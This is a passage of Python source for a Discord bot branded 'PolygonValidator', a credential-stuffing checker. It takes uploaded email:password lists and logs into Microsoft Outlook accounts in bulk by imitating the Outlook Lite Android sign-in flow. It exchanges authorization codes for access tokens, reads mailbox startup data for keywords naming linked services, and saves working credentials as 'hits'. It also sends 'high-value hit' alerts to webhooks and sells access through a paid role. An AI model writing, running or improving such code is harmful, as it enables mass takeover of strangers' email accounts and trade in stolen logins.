            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": Code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        responsef = session.post(urlf, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=10)
        if responsef.status_code != 200:
            return {"status": "failure", "reason": "Token exchange failed"}
        j = {}
        try:
            j = responsef.json()
        except Exception:
            return {"status": "failure", "reason": "Invalid token response"}
        token = j.get("access_token")
        if not token:
            return {"status": "failure", "reason": "No access token"}
        headers_prof = {
            "User-Agent": "Outlook-Android/2.0",
            "Accept": "application/json",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip",
        }
        try:
            _ = session.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers_prof, timeout=10)
        except Exception:
            pass
        startup_url = f"https://outlook.live.com/owa/{email}/startupdata.ashx?app=Mini&n=0"
        headers_owa = {
            "Host": "outlook.live.com",
            "content-length": "0",
            "x-owa-sessionid": f"{CID}",
            "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9) AppleWebKit/537.36",
            "action": "StartupData",
            "x-owa-correlationid": f"{CID}",
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*",
            "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate",
            "accept-language": "en-US,en;q=0.9",
        }
        rese = session.post(startup_url, headers=headers_owa, data="", timeout=10).text
        matches = []
        if isinstance(keywords, (list, tuple)):
            text_lower = rese.lower()
            for kw in keywords:
                if not isinstance(kw, str):
                    continue
                if kw.strip() and kw.lower() in text_lower:
                    matches.append(kw)
        return {"status": "success", "matches": matches, "token": token, "cid": CID}
    except requests.exceptions.RequestException:
        return {"status": "failure", "reason": "Network error"}
    except Exception as e:
        return {"status": "failure", "reason": f"Unexpected error: {str(e)}"}

def save_processed_email(user_id: int, email: str):
    processed_file = f"results/temp/{user_id}/processed_{user_id}.txt"
    try:
        with open(processed_file, "a", encoding="utf-8") as f:
            f.write(f"{email}\n")
    except Exception as e:
        print(f"Error saving processed email for user {user_id}: {e}")

def save_result_for_user(user_id: int, services: list[str], email: str, password: str):
    save_hit_to_hits_file(user_id, email, password, services)

def get_results_file(user_id: int):
    temp_path = f"results/temp/{user_id}/results.txt"
    if not os.path.exists(temp_path):
        return None
    return temp_path

async def send_webhook(url: str, embed: discord.Embed):
    async with aiohttp.ClientSession() as session:
        try:
            await session.post(url, json={"embeds": [embed.to_dict()]})
        except Exception as e:
            print(f"Error sending webhook: {e}")

async def send_session_complete_webhook(user_id: int):
    session = get_user_session(user_id)
    webhook_url = session.get("webhook_url")
    if not webhook_url:
        return
    try:
        total_checked = session.get("total_checked", 0)
        good_count = session.get("good_count", 0)
        bad_count = session.get("bad_count", 0)
        service_hits = session.get("service_hits", {})
        top_services = sorted(
            [(s, len(hits)) for s, hits in service_hits.items()],
            key=lambda x: x[1],
            reverse=True
        )[:3]
        top_services_str = ", ".join(f"{s.title()} ({c})" for s, c in top_services) if top_services else "None"

        embed = discord.Embed(
            title="✅ PolygonValidator: Session Complete",
            color=0x00FF00,
            timestamp=datetime.utcnow()
        )
        embed.add_field(
            name="User",
            value=f"<@{user_id}>",
            inline=False
        )
        embed.add_field(
            name="Stats",
            value=f"Total Checked: {total_checked}\nValid: {good_count}\nInvalid: {bad_count}\nTop Services: {top_services_str}",
            inline=False
        )
        embed.set_footer(
            text="PolygonValidator • Premium Validation",
            icon_url=BANNER_URL
        )
        await send_webhook(webhook_url, embed)
    except Exception as e:
        print(f"Error in send_session_complete_webhook for user {user_id}: {e}")

async def send_high_value_hit_webhook(user_id: int, email: str, service: str):
    session = get_user_session(user_id)
    webhook_url = session.get("webhook_url")
    if not webhook_url:
        return
    try:
        embed = discord.Embed(
            title="🔥 PolygonValidator: High-Value Hit Detected",
            color=0xFFD700,
            timestamp=datetime.utcnow()
        )
        embed.add_field(
            name="User",
            value=f"<@{user_id}>",
            inline=False
        )
        embed.add_field(
            name="Details",
            value=f"Account: {email}\nService: {service}\nSession: {session['session_timestamp']}",
            inline=False
        )
        embed.set_footer(
            text="PolygonValidator • Premium Validation",
            icon_url=BANNER_URL
        )
        await send_webhook(webhook_url, embed)
    except Exception as e:
        print(f"Error in send_high_value_hit_webhook for user {user_id}: {e}")

def check_allowed_wrapper(func: Callable[..., Any]) -> Callable[..., Any]:
    @functools.wraps(func)
    async def wrapper(interaction: discord.Interaction, *args: Any, **kwargs: Any) -> Any:
        # STEP 1: CHECK CHANNEL FIRST - ABSOLUTE REQUIREMENT
        if not interaction.channel:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        if interaction.channel.id != ALLOWED_CHANNEL_ID:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        # STEP 2: Check locked
        if locked:
            await interaction.response.send_message("The checker is currently locked.", ephemeral=True)
            return
        
        # STEP 3: Check guild
        if not interaction.guild or interaction.guild.id != REQUIRED_GUILD_ID:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        # STEP 4: Get member and check role
        member = None
        if isinstance(interaction.user, discord.Member):
            member = interaction.user
        else:
            try:
                member = await interaction.guild.fetch_member(interaction.user.id)
            except:
                await interaction.response.send_message("not everything is free", ephemeral=True)
                return
        
        if not member:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        # STEP 5: Check role - MUST have this exact role ID
        role_found = False
        for role in member.roles:
            if role.id == REQUIRED_ROLE_ID:
                role_found = True
                break
        
        if not role_found:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        # All checks passed
        return await func(interaction, *args, **kwargs)
    return wrapper

def checker_restriction(func: Callable[..., Any]) -> Callable[..., Any]:
    @functools.wraps(func)
    async def wrapper(interaction: discord.Interaction, *args: Any, **kwargs: Any) -> Any:
        # DUPLICATE CHANNEL CHECK - This runs BEFORE check_allowed_wrapper due to decorator order
        if not interaction.channel or interaction.channel.id != ALLOWED_CHANNEL_ID:
            await interaction.response.send_message("not everything is free", ephemeral=True)
            return
        
        return await func(interaction, *args, **kwargs)
    return wrapper

async def build_stats_embed(user_id: int) -> discord.Embed:
    session = get_user_session(user_id)
    total_lines = session.get("total_lines", 0)
    total_checked = session.get("total_processed", 0)
    good_count = session.get("good_count", 0)
    bad_count = session.get("bad_count", 0)
    session_start = session.get("session_start", time.time())

    timestamps = session.get("check_timestamps", deque())
    now = time.time()
    recent_checks = sum(1 for t in timestamps if now - t <= 60)
    speed = recent_checks

    session_duration = now - session_start
    hours, remainder = divmod(int(session_duration), 3600)
    minutes, seconds = divmod(remainder, 60)
    duration_str = f"{hours:02d}:{minutes:02d}:{seconds:02d}"

    success_rate = (good_count / total_checked * 100) if total_checked > 0 else 0.0

    progress_percentage = (total_checked / total_lines * 100) if total_lines > 0 else 0.0
    bar_length = 25
    filled = int(bar_length * progress_percentage / 100)
    progress_bar = "▣" * filled + "□" * (bar_length - filled)

    service_hits = session.get("service_hits", {})
    service_results = ""
    if service_hits:
        top_services = sorted(
            [(service, len(hits)) for service, hits in service_hits.items()],
            key=lambda x: x[1],
            reverse=True
        )
        display_count = min(10, len(top_services))
        service_lines = []
        for service, count in top_services[:display_count]:
            emoji = (
                "🏆" if count >= 20 else
                "🔥" if count >= 10 else
                "✨" if count >= 5 else
                "🔹"
            )
            service_lines.append(f"{emoji} `{count}x` {service.title()}")
        if len(top_services) > display_count:
            remaining = len(top_services) - display_count
            service_lines.append(f"**+{remaining} more** *(view complete list in DMs)*")
        service_results = "\n".join(service_lines)

    embed = discord.Embed(
        title="📍 PolygonValidator | Validation Hub",
        description="Unleashing the Power of Account Validation",
        color=0x008080
    )
    embed.set_image(url=BANNER_URL)
    embed.add_field(
        name="📊 Validation Statistics",
        value=(
            f"🔢 **Total Accounts:** `{total_lines:,}`\n"
            f"⚙️ **Processed:** `{total_checked:,}`\n"
            f"✅ **Valid Accounts:** `{good_count:,}`\n"
            f"❌ **Invalid Accounts:** `{bad_count:,}`\n"
            f"📈 **Success Rate:** `{success_rate:.1f}%`\n"
            f"🚀 **Speed:** `{speed:.1f}/min`\n"
            f"⏱️  **Duration:** `{duration_str}`"
        ),
        inline=False
    )
    progress_status = "📋 Active" if progress_percentage < 100 else "✅ Complete"
    embed.add_field(
        name=f"📈 Progress • {progress_status}",
        value=(
            f"```\n{progress_bar}\n{progress_percentage:.1f}% Complete\n```\n"
            f"Remaining: `{total_lines - total_checked:,}` accounts"
        ),
        inline=False
    )
    if service_hits:
        embed.add_field(
            name="📌 Most Hits",
            value=service_results,
            inline=False
        )
    else:
        embed.add_field(
            name="🔍 Scanning for Services",
            value="No service hits discovered yet...",
            inline=False
        )
    embed.set_footer(
        text="PolygonValidator • Premium Account Validation",
        icon_url=BANNER_URL
    )
    embed.timestamp = discord.utils.utcnow()
    return embed

async def create_welcome_embed() -> discord.Embed:
    embed = discord.Embed(
        title="📍 Welcome to PolygonValidator",
        description="Thank you for using our premium validation service! Here are your results:",
        color=0x5865F2
    )
    embed.set_image(url=BANNER_URL)
    embed.add_field(
        name="🔑 Key Features",
        value=(
            "• Advanced multi-service validation\n"
            "• Real-time progress tracking\n"
            "• Organized results by service\n"
            "• Multi-hit detection\n"
            "• Premium performance"
        ),
        inline=False
    )
    embed.set_footer(
        text="PolygonValidator • Premium Validation",
        icon_url=BANNER_URL
    )
    embed.timestamp = discord.utils.utcnow()
    return embed

async def dm_results(user: discord.User) -> None:
    dm_channel = await user.create_dm()
    session = get_user_session(user.id)
    
    try:
        await dm_channel.send(embed=await create_welcome_embed())
    except Exception as e:
        print(f"Error sending welcome embed to user {user.id}: {e}")

    temp_path = f"results/temp/{user.id}"
    results_file = os.path.join(temp_path, "results.txt")
    if session["temp_hits"]:
        try:
            with open(results_file, "w", encoding="utf-8") as f:
                f.write("\n".join(session["temp_hits"]))
        except Exception as e:
            print(f"Error writing results file for user {user.id}: {e}")
            embed = discord.Embed(
                title="Error",
                description="Failed to write results file. Please try again.",
                color=0xFF0000
            )
            embed.set_footer(
                text="PolygonValidator • Premium Validation",
                icon_url=BANNER_URL
            )
            await dm_channel.send(embed=embed)
            return

    results_file_path = get_results_file(user.id)
    if not results_file_path:
        embed = discord.Embed(
            title="No Results Available",
            description="No valid accounts were found during the validation process.",
            color=0x5865F2
        )
        embed.set_footer(
            text="PolygonValidator • Premium Validation",
            icon_url=BANNER_URL
        )
        try:
            await dm_channel.send(embed=embed)
        except Exception as e:
            print(f"Error sending no results embed to user {user.id}: {e}")
        return

    total_lines = session.get("total_lines", 0)
    good_count = session.get("good_count", 0)
    bad_count = session.get("bad_count", 0)
    service_hits = session.get("service_hits", {})

    service_results = "No service hits recorded." if not service_hits else "\n".join(
        f"• {service.title()}: {len(hits)} hits" for service, hits in sorted(
            service_hits.items(), key=lambda x: len(x[1]), reverse=True
        )[:10]
    ) + (f"\n• +{len(service_hits) - 10} more services..." if len(service_hits) > 10 else "")

    embed = discord.Embed(
        title="📍 Validation Results Summary",
        color=0x5865F2
    )
    embed.add_field(
        name="📊 Statistics",
        value=(
            f"• Total accounts checked: `{total_lines}`\n"
            f"• Valid accounts: `{good_count}`\n"
            f"• Invalid accounts: `{bad_count}`"
        ),
        inline=False
    )
    if service_hits:
        embed.add_field(
            name="📌 Service Hits",
            value=service_results,
            inline=False
        )
    embed.set_footer(
        text="PolygonValidator • Premium Validation",
        icon_url=BANNER_URL
    )
    embed.timestamp = discord.utils.utcnow()

    try:
        await dm_channel.send(embed=embed)
    except Exception as e:
        print(f"Error sending summary embed to user {user.id}: {e}")

    try:
        with open(results_file_path, "rb") as f:
            attachment = discord.File(f, filename="results.txt")
            await dm_channel.send("Here are your results:", file=attachment)
    except Exception as e:
        print(f"Error sending results file to user {user.id}: {e}")

    try:
        shutil.rmtree(temp_path, ignore_errors=True)
    except Exception as e:
        print(f"Error cleaning up temp folder for user {user.id}: {e}")

def save_hit_to_hits_file(user_id: int, email: str, password: str, services: list[str]):
    session = get_user_session(user_id)
    timestamp = session["session_timestamp"]
    permanent_path = f"results/permanent/{user_id}"
    try:
        os.makedirs(permanent_path, exist_ok=True)
    except Exception as e:
        print(f"Error creating directories for user {user_id}: {e}")
        return
    
    service_str = "No services" if not services else ", ".join(services)
    hit_content = f"{email}:{password} - Services: {service_str}"
    
    session["temp_hits"].append(hit_content)
    
    permanent_filename = os.path.join(permanent_path, f"hits_{timestamp}.txt")
    try:
        with open(permanent_filename, "a", encoding="utf-8") as f:
            f.write(hit_content + "\n")
    except Exception as e:
        print(f"Error saving hit to permanent file for user {user_id}: {e}")

    for service in services:
        if service in HIGH_VALUE_SERVICES:
            asyncio.create_task(send_high_value_hit_webhook(user_id, email, service))

def check_all_file(file_content: str, user_id: int, batch_size: int = 50) -> None:
    session = get_user_session(user_id)
    lines = file_content.splitlines()
    valid_lines = [line.strip() for line in lines if ":" in line]
    
    # Fix total_lines calculation - set it here based on actual valid lines
    session["total_lines"] = len(valid_lines)
    
    # Check 10k account limit
    if len(valid_lines) > 10000:
        session["error_message"] = "10000+ accounts detected! Please use a smaller file (max 10,000 accounts)."
        return

    session["processed_emails"] = load_processed_emails(user_id)
    unprocessed_lines = [line for line in valid_lines if line.split(":", 1)[0] not in session["processed_emails"]]

    batches = [unprocessed_lines[i:i + batch_size] for i in range(0, len(unprocessed_lines), batch_size)]
    max_retries = 3
    all_processed = False

    with concurrent.futures.ThreadPoolExecutor(max_workers=20) as executor:
        for attempt in range(max_retries):
            if session["should_stop"] or all_processed:
                break
            futures = []
            for batch in batches:
                if session["should_stop"]:
                    break
                future = executor.submit(process_batch, batch, user_id)
                futures.append(future)
            
            unfinished = []
            for future in futures:
                try:
                    future.result(timeout=STALL_TIMEOUT * 2)
                except (concurrent.futures.TimeoutError, Exception):
                    print(f"Batch processing issue for user {user_id}, continuing...")
                    unfinished.append(future)
            
            if not unfinished:
                all_processed = True
                break

            print(f"Retrying {len(unfinished)} stalled batches for user {user_id}, attempt {attempt + 2}/{max_retries}")
            batches = [batch for i, batch in enumerate(batches) if i in [futures.index(f) for f in unfinished]]
            futures = [executor.submit(process_batch, batch, user_id) for batch in batches]

    if not all_processed and not session["should_stop"]:
        print(f"Max retries reached for user {user_id}, continuing with partial results")

def process_batch(batch: list[str], user_id: int):
    session = get_user_session(user_id)
    for line in batch:
        if session["should_stop"]:
            break
        email, password = line.split(":", 1)
        if email in session["processed_emails"]:
            continue
        try:
            # Use all service keywords instead of user-provided keywords
            all_keywords = list(ALL_SERVICE_MAPPING.values())
            result = check_inbox(email, password, all_keywords)
            if result.get("status") == "success":
                matches = result.get("matches", [])
                services_list = [REVERSE_SERVICE_MAPPING.get(match, None) for match in matches if REVERSE_SERVICE_MAPPING.get(match)]
                line_key = f"{email}:{password}"
                with user_sessions_lock:
                    session["good_count"] += 1
                    session["total_checked"] += 1
                    session["total_processed"] = session["total_checked"]
                    session["check_timestamps"].append(time.time())
                if services_list:
                    for service in services_list:
                        key = service.lower()
                        if line_key not in session["results_cache"].get(key, set()):
                            session["results_cache"].setdefault(key, set()).add(line_key)
                            session["service_hits"].setdefault(key, []).append(service)
                save_hit_to_hits_file(user_id, email, password, services_list)
            else:
                with user_sessions_lock:
                    session["bad_count"] += 1
                    session["total_checked"] += 1
                    session["total_processed"] = session["total_checked"]
                    session["check_timestamps"].append(time.time())
            save_processed_email(user_id, email)
            session["processed_emails"].add(email)
            with user_sessions_lock:
                session["last_progress_time"] = time.time()
        except Exception as e:
            print(f"Error processing {email}: {e}")
            with user_sessions_lock:
                session["last_progress_time"] = time.time()

def all_checker_logic(user_id: int, Email: str, Password: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        # Generate UUID
        UUID = str(uuid.uuid4())

        # Step 1: Check account type with odc.officeapps.live.com
        headers = {
            "X-OneAuth-AppName": "Outlook Lite",
            "X-Office-Version": "3.11.0-minApi24",
            "X-CorrelationId": UUID,
            "X-Office-Application": "145",
            "X-OneAuth-Version": "1.83.0",
            "X-Office-Platform": "Android",
            "X-Office-Platform-Version": "28",
            "Enlightened-Hrd-Client": "0",
            "X-OneAuth-AppId": "com.microsoft.outlooklite",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)",
            "Host": "odc.officeapps.live.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        r = requests.get(
            f"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={Email}",
            headers=headers,
            timeout=5
        )
        if r.status_code != 200:
            print(f"Could not check account type for {Email}, status code: {r.status_code}")
            return

        # Check account type (MSAccount for success)
        response_text = r.text
        if any(key in response_text for key in ["Neither", "Both", "Placeholder", "OrgId"]):
            print(f"{Colors.RED}{Colors.BOLD}[INVALID]{Colors.RESET} {Colors.RED}Invalid account type for {Email}{Colors.RESET}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            return
        if "MSAccount" not in response_text:
            print(f"Account type check failed for {Email}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            return

        # Step 2: OAuth authorization request
        headers = {
            "Host": "login.microsoftonline.com",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "return-client-request-id": "false",
            "client-request-id": str(uuid.uuid4()),
            "x-ms-sso-ignore-sso": "1",
            "correlation-id": UUID,
            "x-client-ver": "1.1.0+9e54a0d1",
            "x-client-os": "28",
            "x-client-sku": "MSAL.xplat.android",
            "x-client-src-sku": "MSAL.xplat.android",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9"
        }
        r = requests.get(
            "https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize"
            "?client_info=1&haschrome=1"
            f"&login_hint={Email}"
            "&mkt=en"
            "&response_type=code"
            "&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59"
            "&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access"
            "&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D",
            headers=headers,
            timeout=5
        )
        if r.status_code != 200:
            print(f"Could not get OAuth params for {Email}, status code: {r.status_code}, response: {r.text}")
            return
        cok = r.cookies.get_dict()
        text = r.text
        if "urlPost:'" not in text:
            print(f"Failed parsing for {Email}: 'urlPost' not found in response")
            return
        url_post = text.split("urlPost:'")[1].split("'")[0]
        PPFT = text.split('name="PPFT" id="i0327" value="')[1].split('"')[0]
        AD = r.url.split("haschrome=1")[0]
        MSPRequ = cok.get("MSPRequ", "")
        uaid = cok.get("uaid", "")
        RefreshTokenSso = cok.get("RefreshTokenSso", "")
        MSPOK = cok.get("MSPOK", "")
        OParams = cok.get("OParams", "")
        do_login_protocol_all(user_id, Email, Password, url_post, PPFT, AD, MSPRequ, uaid, RefreshTokenSso, MSPOK, OParams)
        with user_sessions_lock:
            session["check_timestamps"].append(time.time())
    except requests.exceptions.RequestException as e:
        print(f"Network error in all_checker_logic for {Email}: {e}")
    except Exception as e:
        print(f"Unexpected error in all_checker_logic for {Email}: {e}")

def do_login_protocol_all(user_id: int, Email: str, Password: str, URL: str, PPFT: str,
                          AD: str, MSPRequ: str, uaid: str, RefreshTokenSso: str, MSPOK: str, OParams: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        data_str = (
            f"i13=1&login={Email}&loginfmt={Email}&type=11&LoginOptions=1"
            "&lrt=&lrtPartition=&hisRegion=&hisScaleUnit="
            f"&passwd={Password}"
            "&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid="
            f"&PPFT={PPFT}"
            "&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0"
            "&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960"
        )
        headers = {
            "Host": "login.live.com",
            "Connection": "keep-alive",
            "Content-Length": str(len(data_str)),
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "Origin": "https://login.live.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9",
            "X-Requested-With": "com.microsoft.outlooklite",
            "Sec-Fetch-Site": "same-origin",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-User": "?1",
            "Sec-Fetch-Dest": "document",
            "Referer": f"{AD}haschrome=1",
            "Accept-Encoding": "gzip, deflate",
            "Accept-Language": "en-US,en;q=0.9",
            "Cookie": (
                f"MSPRequ={MSPRequ};uaid={uaid}; RefreshTokenSso={RefreshTokenSso}; "
                f"MSPOK={MSPOK}; OParams={OParams}; MicrosoftApplicationsTelemetryDeviceId={uuid.uuid4()}"
            )
        }
        res = requests.post(URL, data=data_str, headers=headers, allow_redirects=False, timeout=5)
        cook = res.cookies.get_dict()
        hh = res.headers
        error_count = res.text.lower().count("error")
        
        # Success conditions
        if (any(k in cook for k in ["JSH", "JSHP", "ANON", "WLSSC"]) or
            "https://login.live.com/oauth20_desktop.srf?" in hh.get("Location", "") or
            "fntobu-y" in res.text):
            with user_sessions_lock:
                session["good_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            do_get_token_all(user_id, Email, Password, cook, hh)
        # Failure conditions
        elif ("account or password is incorrect" in res.text or
              error_count > 0 or
              "https://account.live.com/identity/confirm" in res.text or
              "action=\"https://account.live.com/Consent/Update" in res.text or
              "https://account.live.com/recover" in res.text or
              "https://account.live.com/Abuse" in res.text or
              "https://login.live.com/finisherror.srf" in hh.get("Location", "")):
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            print(f"Bad Account: {Email} | {Password}")
        # Ban condition
        elif "too many times with" in res.text:
            print(f"{Colors.YELLOW}{Colors.BOLD}[WARNING]{Colors.RESET} {Colors.YELLOW}Banned account attempt for {Email}{Colors.RESET}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
        else:
            print(f"Unexpected response for {Email}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
    except requests.exceptions.RequestException as e:
        print(f"Network error in do_login_protocol_all for {Email}: {e}")
        with user_sessions_lock:
            session["bad_count"] += 1
            session["total_checked"] += 1
            session["total_processed"] = session["total_checked"]
    except Exception as e:
        print(f"Unexpected error in do_login_protocol_all for {Email}: {e}")
        with user_sessions_lock:
            session["bad_count"] += 1
            session["total_checked"] += 1
            session["total_processed"] = session["total_checked"]

def do_get_token_all(user_id: int, Email: str, Password: str, cook: dict, hh: dict):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        if "Location" not in hh:
            print(f"No location header for {Email}")
            return
        loc = hh["Location"]
        if "code=" not in loc:
            print(f"No code= param for {Email}")
            return
        code = loc.split("code=")[1].split("&")[0]
        CID = cook.get("MSPCID", "").upper()
        url = "https://login.microsoftonline.com/consumers/oauth2/v2.0/token"
        data = {
            "client_info": "1",
            "client_id": "e9b154d0-7658-433b-bb25-6b8e0a8a7c59",
            "redirect_uri": "msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D",
            "grant_type": "authorization_code",
            "code": code,
            "scope": "profile openid offline_access https://outlook.office.com/M365.Access"
        }
        resp = requests.post(url, data=data, headers={"Content-Type": "application/x-www-form-urlencoded"}, timeout=5)
        token = resp.json().get("access_token")
        if token:
            do_get_info_all(user_id, Email, Password, token, CID)
        else:
            print(f"No token in response for {Email}")
    except requests.exceptions.RequestException as e:
        print(f"Network error in do_get_token_all for {Email}: {e}")
    except Exception as e:
        print(f"Unexpected error in do_get_token_all for {Email}: {e}")

def do_get_info_all(user_id: int, Email: str, Password: str, token: str, CID: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        headers = {
            "User-Agent": "Outlook-Android/2.0",
            "Pragma": "no-cache",
            "Accept": "application/json",
            "ForceSync": "false",
            "Authorization": f"Bearer {token}",
            "X-AnchorMailbox": f"CID:{CID}",
            "Host": "substrate.office.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        r = requests.get("https://substrate.office.com/profileb2/v2.0/me/V1Profile", headers=headers, timeout=5).json()
        info_name = r.get("names", [])
        display_name = info_name[0]["displayName"] if info_name else "Unknown"

        url = f"https://outlook.live.com/owa/{Email}/startupdata.ashx?app=Mini&n=0"
        headers2 = {
            "Host": "outlook.live.com",
            "content-length": "0",
            "x-owa-sessionid": f"{CID}",
            "x-req-source": "Mini",
            "authorization": f"Bearer {token}",
            "user-agent": "Mozilla/5.0 (Linux; Android 9) AppleWebKit/537.36",
            "action": "StartupData",
            "x-owa-correlationid": f"{CID}",
            "ms-cv": "YizxQK73vePSyVZZXVeNr+.3",
            "content-type": "application/json; charset=utf-8",
            "accept": "*/*",
            "origin": "https://outlook.live.com",
            "x-requested-with": "com.microsoft.outlooklite",
            "sec-fetch-site": "same-origin",
            "sec-fetch-mode": "cors",
            "sec-fetch-dest": "empty",
            "referer": "https://outlook.live.com/",
            "accept-encoding": "gzip, deflate",
            "accept-language": "en-US,en;q=0.9"
        }
        rese = requests.post(url, headers=headers2, data="", timeout=5).text

        services_list = []
        for service, marker in ALL_SERVICE_MAPPING.items():
            if marker in rese:
                services_list.append(service)
        
        if services_list:
            line = f"{Email}:{Password}"
            for service_name in services_list:
                if line not in session["results_cache"].get(service_name.lower(), set()):
                    session["results_cache"].setdefault(service_name.lower(), set()).add(line)
                    session["service_hits"].setdefault(service_name.lower(), []).append(display_name)
            save_hit_to_hits_file(user_id, Email, Password, services_list)
            print(f"{Colors.GREEN}{Colors.BOLD}[VALID]{Colors.RESET} {Colors.GREEN}Good login with services: {Email} | {Password} => {services_list}{Colors.RESET}")
        else:
            save_hit_to_hits_file(user_id, Email, Password, [])
            print(f"{Colors.GREEN}{Colors.BOLD}[VALID]{Colors.RESET} {Colors.GREEN}Account with no service hit: {Email} | {Password}{Colors.RESET}")
            
    except requests.exceptions.RequestException as e:
        print(f"{Colors.YELLOW}{Colors.BOLD}[ERROR]{Colors.RESET} {Colors.YELLOW}Network error in do_get_info_all for {Email}: {e}{Colors.RESET}")
    except Exception as e:
        print(f"{Colors.YELLOW}{Colors.BOLD}[ERROR]{Colors.RESET} {Colors.YELLOW}Unexpected error in do_get_info_all for {Email}: {e}{Colors.RESET}")

def one_checker_logic(user_id: int, Email: str, Password: str, service_email: str):
    session = get_user_session(user_id)
    if session["should_stop"]:
        return
    try:
        UUID = str(uuid.uuid4())
        headers = {
            "X-OneAuth-AppName": "Outlook Lite",
            "X-Office-Version": "3.11.0-minApi24",
            "X-CorrelationId": UUID,
            "X-Office-Application": "145",
            "X-OneAuth-Version": "1.83.0",
            "X-Office-Platform": "Android",
            "X-Office-Platform-Version": "28",
            "Enlightened-Hrd-Client": "0",
            "X-OneAuth-AppId": "com.microsoft.outlooklite",
            "User-Agent": "Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)",
            "Host": "odc.officeapps.live.com",
            "Connection": "Keep-Alive",
            "Accept-Encoding": "gzip"
        }
        r = requests.get(
            f"https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress={Email}",
            headers=headers,
            timeout=5
        )
        if r.status_code != 200:
            print(f"Could not check account type for {Email}, status code: {r.status_code}")
            return

        response_text = r.text
        if any(key in response_text for key in ["Neither", "Both", "Placeholder", "OrgId"]):
            print(f"Invalid account type for {Email}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            return
        if "MSAccount" not in response_text:
            print(f"Account type check failed for {Email}")
            with user_sessions_lock:
                session["bad_count"] += 1
                session["total_checked"] += 1
                session["total_processed"] = session["total_checked"]
            return

        headers = {
            "Host": "login.microsoftonline.com",
            "Connection": "keep-alive",
            "Upgrade-Insecure-Requests": "1",
            "User-Agent": "Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0",
